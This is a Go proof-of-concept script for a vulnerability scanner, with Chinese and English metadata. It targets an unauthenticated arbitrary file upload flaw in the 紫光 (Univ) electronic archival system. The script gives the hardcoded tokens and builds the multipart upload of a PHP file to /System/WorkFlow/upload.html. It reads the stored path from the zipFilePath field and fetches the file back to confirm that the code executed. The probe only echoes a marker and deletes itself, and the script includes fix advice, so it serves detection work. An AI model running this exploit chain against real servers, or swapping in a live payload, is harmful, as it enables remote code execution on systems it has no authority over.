//go:build ignore

// @meta:Name=紫光电子档案管理系统 WorkFlow upload 任意文件上传
// @meta:Level=high
// @meta:Description=紫光电子档案管理系统 /System/WorkFlow/upload.html 接口使用可预测的固定 token（URL 中的 token 参数与表单 token 字段均为硬编码值），未认证即可上传文件，上传响应 JSON 的 zipFilePath 字段暴露落盘路径，文件经 /tmp/System/WorkFlow/ 路径可被直接访问。
// @meta:Description+=本 POC 上传内容为回显随机数字标记并自删除的 PHP 探针，从响应 JSON 提取 zipFilePath 拼接到 /tmp/System/WorkFlow/import 路径回读验证；判定依据为回读响应中出现上传时随机生成的数字标记。
// @meta:Solution=升级到官方修复版本；废除硬编码 token 改为服务端随机签发的一次性令牌，限制上传目录的脚本解析权限，响应中不回显服务端落盘路径。
// @meta:Lang=php
// @meta:Tags=fileupload
// @meta:Confidence=85
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=Univ archival system WorkFlow upload Arbitrary File Upload
// @meta:Description.en=The /System/WorkFlow/upload.html endpoint of the Univ electronic archival system accepts unauthenticated uploads using hardcoded tokens, and the JSON response leaks the server path via zipFilePath. This POC uploads a self-deleting PHP probe echoing a random digit marker and verifies retrieval under /tmp/System/WorkFlow/.
// @meta:Solution.en=Apply the vendor patch; replace hardcoded tokens with server-issued one-time values, disable script execution in upload directories, and never echo server paths in responses.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	fname := scan.ToLower(scan.RandAlpha(10))
	randstr := scan.RandNum(8)

	// 步骤1：利用硬编码 token 上传自删除 PHP 探针
	b := "tsconv" + scan.RandAlpha(12)
	php := "<?php echo \"" + randstr + "\";unlink(__FILE__); ?>"
	body := "--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"userID\"\r\n\r\n" +
		"admin\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"fondsid\"\r\n\r\n" +
		"1\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"comid\"\r\n\r\n" +
		"1\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"token\"\r\n\r\n" +
		"affe447f075bac53a7e568e833391e67\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"Filedata\"; filename=\"" + fname + ".php\"\r\n" +
		"Content-Type: multipart/form-data\r\n\r\n" +
		php + "\r\n" +
		"--" + b + "--\r\n"
	resp := scan.HTTP("POST", base+"/System/WorkFlow/upload.html?token=5117e82385cef4c12547fdd4c028b97a1-1", map[string]string{
		"Content-Type": "multipart/form-data; boundary=" + b,
	}, body)
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}

	// 步骤2：从响应 JSON 提取落盘路径 zipFilePath
	zfp := scan.JSONGet(resp.Body, "zipFilePath")
	if zfp == "" {
		return
	}

	// 拼接 /tmp/System/WorkFlow/import + zipFilePath 中 import 之后的部分
	prefix := scan.RegexExtract(zfp, `(.*)/import`)
	if prefix == "" {
		return
	}
	suffix := scan.Substr(zfp, scan.Len(prefix)+7, scan.Len(zfp))

	// 步骤3：回读验证
	url3 := base + "/tmp/System/WorkFlow/import" + suffix
	resp3 := scan.HTTP("GET", url3, nil, "")
	if resp3.Error != "" || resp3.StatusCode == 0 {
		return
	}

	if resp3.StatusCode == 200 && scan.Contains(resp3.Body, randstr) {
		scan.Report(scan.VulnFinding{
			Name:     "紫光电子档案管理系统 WorkFlow upload 任意文件上传",
			Detail:   "接口使用硬编码 token 且未做认证校验，可上传任意 PHP 文件并经 /tmp/System/WorkFlow/ 路径访问（探针已自删除）",
			Evidence: "上传响应 zipFilePath=" + zfp + "，回读命中随机数字标记 " + randstr,
			Level:    "high",
			URL:      url3,
		})
	}
}
